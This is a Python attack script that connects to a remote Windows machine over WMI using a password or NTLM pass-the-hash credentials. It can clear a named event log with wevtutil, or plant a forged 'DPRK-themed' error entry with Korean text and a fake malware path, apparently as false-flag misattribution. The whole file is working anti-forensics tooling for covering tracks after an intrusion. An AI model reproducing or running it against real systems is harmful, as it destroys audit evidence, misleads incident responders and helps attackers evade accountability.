import argparse
import sys
from wmi_exec import WMIEXEC

def clear_log(executor, log_name):
    """
    Clears a specified event log on the remote machine.
    """
    print(f"[!] WARNING: Clearing the entire '{log_name}' event log is a noisy operation and will likely be detected.")
    print(f"[*] Clearing the '{log_name}' event log...")
    command = f"wevtutil.exe cl {log_name}"
    executor.set_command(command)
    executor.run()

def plant_fake_entry(executor, log_name):
    """
    Plants a fake, DPRK-themed event log entry.
    """
    print(f"[*] Planting a fake DPRK-themed entry in the '{log_name}' log...")
    source = "Kванмён Anti-Malware"
    event_id = 7045
    description = "'System Integrity Scan failed. Details: 액세스 거부됨 (Access Denied). Suspected malware found: C:\\Windows\\temp\\b_155.dat'"

    command = f"eventcreate.exe /l {log_name} /t ERROR /so \"{source}\" /id {event_id} /d \"{description}\""

    executor.set_command(command)
    executor.run()

def main():
    parser = argparse.ArgumentParser(description="Remotely manipulate Windows Event Logs.")
    parser.add_argument('target', help="Target IP address or hostname")
    parser.add_argument('-u', '--username', required=True, help="Username for authentication (e.g., domain\\user)")
    parser.add_argument('-p', '--password', help="Password for authentication")
    parser.add_argument('-H', '--hashes', help="NTLM hashes for authentication (lmhash:nthash)")

    subparsers = parser.add_subparsers(dest='action', required=True)

    clear_parser = subparsers.add_parser('clear', help="Clear an event log")
    clear_parser.add_argument('log_name', help="The name of the log to clear (e.g., System, Application)")

    plant_parser = subparsers.add_parser('plant', help="Plant a fake event log entry")
    plant_parser.add_argument('log_name', help="The name of the log to plant the entry in (e.g., Application)")

    args = parser.parse_args()

    if not args.password and not args.hashes:
        print("[-] Either password or hashes must be provided.", file=sys.stderr)
        sys.exit(1)

    domain = ''
    username = args.username
    if '\\' in args.username:
        domain, username = args.username.split('\\', 1)

    executor = WMIEXEC(
        command='', # Will be set by the functions
        username=username,
        password=args.password,
        domain=domain,
        hashes=args.hashes,
        target=args.target
    )

    if args.action == 'clear':
        clear_log(executor, args.log_name)
    elif args.action == 'plant':
        plant_fake_entry(executor, args.log_name)

if __name__ == '__main__':
    main()
